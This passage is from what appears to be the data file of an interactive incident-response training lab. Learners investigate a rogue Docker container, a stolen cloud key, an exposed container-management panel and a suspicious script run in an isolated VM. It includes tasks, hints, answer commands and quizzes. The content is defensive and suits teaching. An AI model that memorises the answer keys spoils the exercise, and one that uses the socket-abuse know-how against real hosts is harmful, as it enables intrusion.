srn:skerry:storage:::harbourline-manifests/2026-12/x.csv) && cannot(sync, storage:PutBucketPolicy, srn:skerry:storage:::harbourline-manifests) && cannot(sync, storage:PutObject, srn:skerry:storage:::harbourline-docs/x) && cannot(sync, network:AuthorizeSecurityGroupIngress)",see:{t:"The key and its trace",id:"s-the-key-and-its-trace"},near:[{k:"if",cond:"cannot(sync, storage:PutObject, srn:skerry:storage:::harbourline-manifests/2026-12/x.csv)",html:"Now the copy does not work any more. PutObject needs the resource <code>srn:skerry:storage:::harbourline-manifests/*</code>."},{k:"if",cond:"can(sync, storage:PutObject, srn:skerry:storage:::harbourline-docs/x)",html:"It can still write into other buckets. Name the bucket in the resource."}],hints:["Console: Identity, Policies, <code>sync-manifests</code>, edit the document. Or <code>update-policy</code> in the terminal.","One statement: Allow, <code>storage:PutObject</code>, <code>srn:skerry:storage:::harbourline-manifests/*</code>.","The answer below writes the document into a file, and uses it."],learnHtml:"A script that copies manifests could change firewalls. That is why one stolen file became a big problem. Give it only what it needs.",answer:{cmds:[`echo '{"Version": "2024-05-01", "Statement": [{"Effect": "Allow", "Action": "storage:PutObject", "Resource": "srn:skerry:storage:::harbourline-manifests/*"}]}' > ~/sync.json`,"skerry identity update-policy --policy-name sync-manifests --policy-document file:///home/learner/sync.json"]},titleHtml:"The key belongs to the user <code>sync</code>, who only copies manifests. Change the policy <code>sync-manifests</code>, so that it allows only <code>storage:PutObject</code> into <code>harbourline-manifests</code>"},{id:"origin",title:"Back to the beginning: who started `sys-cache`? Read the logs of the other containers. Which one took the order from the internet?",type:"answer_submitted",prompt:"Container or service",accept:["panel","board-panel-1"],see:{t:"The first door",id:"s-the-first-door"},near:[{k:"ans",v:"board-web-1",html:"The web server has nothing to do with it. Who has the docker socket?"},{k:"ans",v:"web",html:"The web server has nothing to do with it. Who has the docker socket?"}],hints:["Which service has <code>/var/run/docker.sock</code> as a volume?","Read its logs: <code>docker logs board-panel-1</code>","The <strong>panel</strong> took the order: POST /containers/create from 198.51.100.201. It listened on port 9000, for everybody, without a password."],learnHtml:"Somebody gave docker the order to start <code>sys-cache</code>. Who may give orders to docker? Members of the group, and whoever holds the socket. You have seen that line already, in the compose file.",answer:{v:"panel"},titleHtml:"Back to the beginning: who started <code>sys-cache</code>? Read the logs of the other containers. Which one took the order from the internet?"},{id:"fix",title:"Take the service `panel` out of `~/board/compose.yaml`, and bring the project up again, so that the panel is gone and the board still runs",type:"simulated_state",condition:"nobox(board-panel-1) && running(board-web-1) && running(board-api-1) && !has(/home/learner/board/compose.yaml, /docker\\.sock/)",see:{t:"The first door",id:"s-the-first-door"},near:[{k:"if",cond:"!has(/home/learner/board/compose.yaml, /docker\\.sock/) && box(board-panel-1)",html:"The file is right. The old container still runs: compose calls it an orphan. Add <code>--remove-orphans</code>, or remove it by hand."},{k:"if",cond:"nobox(board-panel-1) && has(/home/learner/board/compose.yaml, /docker\\.sock/)",html:"The panel is gone, but it is still in the file. The next <code>up</code> brings it back."},{k:"if",cond:"nobox(board-web-1)",html:"The board is down. Lily will not like that. Bring it up with <code>docker compose up -d</code>."}],hints:["Delete the whole block of <code>panel</code> from the file, with the editor or with <code>nano</code>.","Then <code>docker compose up -d --remove-orphans</code>. An orphan is a container that is not in the file any more.","The answer below writes the whole file, and brings the project up."],learnHtml:"A test that nobody ended. The plan has to change, not only the running container. Otherwise it comes back with the next <code>up</code>.",answer:{cmds:["cd ~/board",`printf '# The berth board\\nservices:\\n  web:\\n    image: nginx:1.27-alpine\\n    ports:\\n      - "8080:80"\\n    restart: unless-stopped\\n  api:\\n    image: registry.harbourline.lab/berth-api:1.5\\n    restart: unless-stopped\\n' > compose.yaml`,"docker compose up -d --remove-orphans"]},titleHtml:"Take the service <code>panel</code> out of <code>~/board/compose.yaml</code>, and bring the project up again, so that the panel is gone and the board still runs"},{id:"isolate",title:"Lily found a strange program on files01, and has put it into the virtual machine `labbox`. Before you touch it: cut the machine off from every network, and take a snapshot `clean`",type:"simulated_state",condition:"vmLike(labbox, nics.0.mode, /^(none|intnet)$/) && vmsnap(labbox, clean)",see:{t:"A safe place to look",id:"s-a-safe-place-to-look"},near:[{k:"if",cond:"vmsnap(labbox, clean) && vmLike(labbox, nics.0.mode, /nat|bridged|hostonly/)",html:"The snapshot is there. The machine can still reach others. Set its network card to &quot;Not attached&quot;, or to an internal network."},{k:"if",cond:"vmLike(labbox, nics.0.mode, /none|intnet/) && !vmsnap(labbox, clean)",html:"It is alone now. Take the snapshot: <code>slipway snapshot labbox take clean</code>."}],hints:["Slipway: select <code>labbox</code>, Settings, Network, Attached to: Not attached. Then Snapshots, Take.","In the terminal: <code>slipway controlvm labbox nic1 null</code>, and <code>slipway snapshot labbox take clean</code>.","Both commands are in the answer below."],learnHtml:"Never start an unknown program on a machine that you need. <code>labbox</code> is a virtual machine for this purpose. But it still has a way out, through NAT. Close it, and take a snapshot, so that you can go back.",answer:{cmds:["slipway controlvm labbox nic1 null","slipway snapshot labbox take clean"]},titleHtml:"Lily found a strange program on files01, and has put it into the virtual machine <code>labbox</code>. Before you touch it: cut the machine off from every network, and take a snapshot <code>clean</code>"},{id:"sample",title:"Run `~/sample/tide-fix.sh` in `labbox`. To which address does it want to talk?",type:"answer_submitted",prompt:"Address",accept:["203.0.113.99"],see:{t:"A safe place to look",id:"s-a-safe-place-to-look"},near:[{k:"ans",v:"198.51.100.201",html:"That is the address of the intruder. The program calls another one. Run it."},{k:"ans",v:"203.0.113.20",html:"That is your own office."}],hints:["Open the screen of <code>labbox</code> with a double click in Slipway, and look at the file with <code>cat</code> first.","<code>bash ~/sample/tide-fix.sh</code>. Without a network, it complains, and the complaint has the address in it.","It wants to talk to <strong>203.0.113.99</strong>."],learnHtml:"The address is hidden in the program, in base64 and backwards, so that a quick look does not find it. Let the program tell you. It cannot reach anybody from here.",answer:{v:"203.0.113.99"},titleHtml:"Run <code>~/sample/tide-fix.sh</code> in <code>labbox</code>. To which address does it want to talk?"},{id:"report",title:"Write the report for Paige",type:"simulated_state",condition:"report.ok",see:{t:"The report",id:"s-the-report"},near:[{k:"if",cond:"app(report)",html:"Fields that do not match your evidence are marked, with a tip where to look."}],hints:["Open Incident Report on the desktop. Every field has its evidence in this lab.","Way in: the panel on port 9000, from 198.51.100.201. The whole disk was mounted. User: sync.","The manifests were open since 22:07. Next time: no open panels, smaller rights."],learnHtml:"Paige has to explain this to people who have never seen a terminal. So write down what is proven, in simple words, with times and addresses.",answer:{steps:["The manifests were open since 22:07.","Next time: no open panels, smaller rights."]},titleHtml:"Write the report for Paige"}],flags:[],quiz:[{id:"q1",prompt:"Why do you save logs and settings before you remove a container?",options:["Docker does not remove it before you have done so","To start the same container again later","They disappear together with the container","To save the disk space that they need"],correct:2,explanation:"Evidence first, then clean up. In a serious case, you would also save its files, with docker export.",promptHtml:"Why do you save logs and settings before you remove a container?",optionsHtml:["Docker does not remove it before you have done so","To start the same container again later","They disappear together with the container","To save the disk space that they need"],explHtml:"Evidence first, then clean up. In a serious case, you would also save its files, with docker export."},{id:"q2",prompt:"Which order is right?",options:["Switch off all computers, then restore the backup","Contain, find all doors, repair, report","Report, contain, repair, look for more doors","Repair everything, then read the logs"],correct:1,explanation:"First stop the damage. But do not forget to look for other doors, before you say that it is over.",promptHtml:"Which order is right?",optionsHtml:["Switch off all computers, then restore the backup","Contain, find all doors, repair, report","Report, contain, repair, look for more doors","Repair everything, then read the logs"],explHtml:"First stop the damage. But do not forget to look for other doors, before you say that it is over."},{id:"q3",prompt:"The intruder tried CreateUser, and got AccessDenied. What does that show?",options:["The key was wrong","Fewer rights make a break-in smaller","Nothing","The cloud was down"],correct:1,explanation:"The policy of sync was too large, but it had no rights for Identity. So there was no second user to find.",promptHtml:"The intruder tried CreateUser, and got AccessDenied. What does that show?",optionsHtml:["The key was wrong","Fewer rights make a break-in smaller","Nothing","The cloud was down"],explHtml:"The policy of sync was too large, but it had no rights for Identity. So there was no second user to find."},{id:"q4",prompt:"Why was it a bad idea to run the strange program on files01?",options:["It could do everything that your user can do","Programs run much slower on a busy server","It would need the password of root first","The program was made for another system"],correct:0,explanation:"In an isolated machine with a snapshot, it can talk to nobody, and one click removes all its traces.",promptHtml:"Why was it a bad idea to run the strange program on files01?",optionsHtml:["It could do everything that your user can do","Programs run much slower on a busy server","It would need the password of root first","The program was made for another system"],explHtml:"In an isolated machine with a snapshot, it can talk to nobody, and one click removes all its traces."},{id:"q5",prompt:"A page to manage containers is really needed. What makes it much safer?",options:["A bigger server with a newer system on it","A container without a name and a label","A login, and no access from outside","Another port that is hard to guess"],correct:2,explanation:"Whoever reaches such a page is root on the host. So only administrators may reach it, and they have to prove who they are.",promptHtml:"A page to manage containers is really needed. What makes it much safer?",optionsHtml:["A bigger server with a newer system on it","A container without a name and a label","A login, and no access from outside","Another port that is hard to guess"],explHtml:"Whoever reaches such a page is root on the host. So only administrators may reach it, and they have to prove who they are."}],groups:[{title:"A strange container",checks:["strange","mount","loot","save","stop"]},{title:"The stolen key",checks:["key","denied","bucket","rule","small"]},{title:"How did they get in?",checks:["origin","fix"]},{title:"The sample, and the report",checks:["isolate","sample","report"]}],walk:`<ol>
<li><code>docker ps</code>, <code>cat ~/board/compose.yaml</code>: sys-cache</li>
<li><code>docker inspect sys-cache</code>: <code>/</code></li>
<li><code>docker logs sys-cache</code>: /home/ops/.skerry/credentials</li>
<li>Save logs and description in <code>~/evidence/</code></li>
<li><code>docker rm -f sys-cache</code></li>
<li>The key of <code>sync</code> to Inactive</li>
<li>Audit log: CreateUser was refused</li>
<li><code>harbourline-manifests</code>: block public access, delete the policy</li>
<li><code>web-sg</code>: remove 22 for 198.51.100.201/32</li>
<li><code>sync-manifests</code>: only storage:PutObject into one bucket</li>
<li><code>docker logs board-panel-1</code>: the panel</li>
<li>Take it out of the file, <code>docker compose up -d --remove-orphans</code></li>
<li><code>slipway controlvm labbox nic1 null</code>, <code>slipway snapshot labbox take clean</code></li>
<li><code>bash ~/sample/tide-fix.sh</code> in labbox: 203.0.113.99</li>
<li>Incident Report</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to work through a case that crosses containers, virtual machines and a cloud</li>
<li>How to save evidence before you clean up</li>
<li>How one mistake opens the next door, and how to break the chain</li>
<li>How to write down what happened</li>
</ul>
<p>This is the last lab of the module. It has no new tool. You need what you have learned in labs 1 to 15, and a clear order. You work with written permission, on systems of Harbourline.</p>
<h2 id="s-the-plan">The plan</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Step</th>
<th>Question</th>
<th>Tools</th>
</tr>
</thead>
<tbody><tr>
<td>1. Look</td>
<td>What is there that should not be there?</td>
<td><code>docker ps</code>, compose file</td>
</tr>
<tr>
<td>2. Save</td>
<td>What will be lost when I clean up?</td>
<td><code>docker logs</code>, <code>docker inspect</code>, <code>&gt;</code></td>
</tr>
<tr>
<td>3. Contain</td>
<td>How do I stop it now?</td>
<td><code>docker rm -f</code>, key to Inactive</td>
</tr>
<tr>
<td>4. Follow</td>
<td>Where else have they been?</td>
<td>Audit log</td>
</tr>
<tr>
<td>5. Close</td>
<td>Which doors have they opened?</td>
<td>Buckets, security groups, policies</td>
</tr>
<tr>
<td>6. Repair</td>
<td>What let them in?</td>
<td>Compose file</td>
</tr>
<tr>
<td>7. Report</td>
<td>What happened, in simple words?</td>
<td>Incident Report</td>
</tr>
</tbody></table></div>
<p>Do not be too fast with step 3. And do not be too slow with it either: while the key works, somebody can use it.</p>
<h2 id="s-where-to-look">Where to look</h2>
<p>A compose file is a plan. Compare it with what is running:</p>
<pre><code>cat ~/board/compose.yaml
docker ps
docker inspect -f &#39;{{range .Mounts}}{{.Source}} {{.Destination}}{{end}}&#39; NAME
docker logs NAME
</code></pre>
<p>What starts a container by itself, over the network? Anything that can talk to the <strong>docker socket</strong>, <code>/var/run/docker.sock</code>. A web page that has it is a remote control for the whole server.</p>
<p>If the whole disk of the host is mounted in <code>/host</code>, then <code>/host/home/ops/...</code> in the container is <code>/home/ops/...</code> on the host.</p>
<h2 id="s-evidence-first">Evidence first</h2>
<p>The logs and settings of a container disappear together with it. Save them first:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Keeps</th>
</tr>
</thead>
<tbody><tr>
<td><code>docker logs NAME &gt; file.log 2&gt;&amp;1</code></td>
<td>What it printed. <code>2&gt;&amp;1</code> adds the errors</td>
</tr>
<tr>
<td><code>docker inspect NAME &gt; file.json</code></td>
<td>How it was started: options, mounts, times, addresses</td>
</tr>
<tr>
<td><code>docker export NAME &gt; file.tar</code></td>
<td>All its files</td>
</tr>
<tr>
<td><code>sha256sum FILE</code></td>
<td>A fingerprint, to show later that nothing was changed</td>
</tr>
</tbody></table></div>
<p>Write a small diary: time, command, what you saw. In a real case, others will ask, perhaps a year later.</p>
<h2 id="s-the-key-and-its-trace">The key and its trace</h2>
<p>A stolen key works from anywhere. So the order is: <strong>switch it off</strong>, then look at what it did, then close what it has opened.</p>
<pre><code>skerry audit lookup-events --lookup-attributes AttributeKey=Username,AttributeValue=sync
skerry audit lookup-events --lookup-attributes AttributeKey=SourceIPAddress,AttributeValue=198.51.100.201
</code></pre>
<p>Read the events like a story, from the oldest to the newest. Each change needs an answer from you: which bucket, which rule, which user? Failed attempts tell you what stopped them.</p>
<h2 id="s-the-first-door">The first door</h2>
<p>Ask &quot;why&quot; until you come to something that you can change:</p>
<ol>
<li>The manifests were public. Why? Somebody changed the bucket with the key of <code>sync</code></li>
<li>Why did they have the key? A container read it from the disk of files01</li>
<li>Why could it? The whole disk was mounted in it</li>
<li>Who started it? The next task will tell you</li>
<li>Why was that possible?</li>
</ol>
<p>If you repair only number 1, you will be back next week.</p>
<p><code>docker compose up -d --remove-orphans</code> makes the project look exactly like the file. Containers that are not in the file any more are removed.</p>
<h2 id="s-a-safe-place-to-look">A safe place to look</h2>
<p>A strange program belongs into an isolated virtual machine:</p>
<ul>
<li>No network, or an internal network without other machines</li>
<li>No shared folders, no shared clipboard</li>
<li>A <strong>snapshot</strong> before you start, to go back to afterwards</li>
</ul>
<p>Programs hide their addresses, for example in <strong>base64</strong>, a way to write any data with letters. That is not encryption. The program has to unpack it itself, before it can use it. So you can read it, or let it run where nobody answers.</p>
<h2 id="s-the-report">The report</h2>
<p>A good report has one page, and answers six questions: how did they get in, from where, what did they reach, since when, what have we done, what do we change? Write only what you can prove. Write times with the time zone, and addresses exactly. Say clearly what you do not know.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.rfc-editor.org/rfc/rfc3227" target="_blank" rel="noopener noreferrer">RFC 3227, Evidence Collection and Archiving</a></li>
<li><a href="https://docs.docker.com/engine/security/protect-access/" target="_blank" rel="noopener noreferrer">Protect the Docker daemon socket</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/86/final" target="_blank" rel="noopener noreferrer">NIST SP 800-86, Forensic Techniques in Incident Response</a></li>
</ul>
`,module:"07-virtualisation",rabbits:[{id:"graboid",title:"Worms under the containers",story:"In 2019, researchers found a worm that travelled from one open docker engine to the next, started a container on each, and mined cryptocurrency there. They called it Graboid, after the giant worms in the film Tremors. Like them, it was fast for a moment, and then lazy for a long time.",clue:"Look for the monster by its name: `graboid`.",when:"tried(/graboid/i)",link:["Graboid, Unit 42","https://unit42.paloaltonetworks.com/graboid-first-ever-cryptojacking-worm-found-in-images-on-docker-hub/"],clueHtml:"Look for the monster by its name: <code>graboid</code>."},{id:"mirror",title:"The man who wrote backwards",story:"The address in the sample was written backwards. Leonardo da Vinci filled thousands of pages like that. Perhaps to hide his ideas, more likely because he was left-handed, and the wet ink would have been on his sleeve. A mirror was enough to break his code. For you, `rev` is enough.",clue:"Write something backwards yourself, with `rev`.",when:"tried(/\\| *rev\\b/) || tried(/^rev\\b/)",link:["Mirror writing","https://en.wikipedia.org/wiki/Mirror_writing"],clueHtml:"Write something backwards yourself, with <code>rev</code>."},{id:"silverblaze",title:"The dog that did nothing",story:"A racehorse disappears at night, and Sherlock Holmes speaks of the curious incident of the dog. But the dog did nothing, says the inspector. That was the curious incident: it knew the thief. Good investigators look for the event that is missing, not only for the ones that are there.",clue:"Ask the logs about the `dog`.",when:"tried(/\\bdog\\b/)",link:["The Adventure of Silver Blaze","https://en.wikipedia.org/wiki/The_Adventure_of_Silver_Blaze"],clueHtml:"Ask the logs about the <code>dog</code>."}]}]};export{o as default};
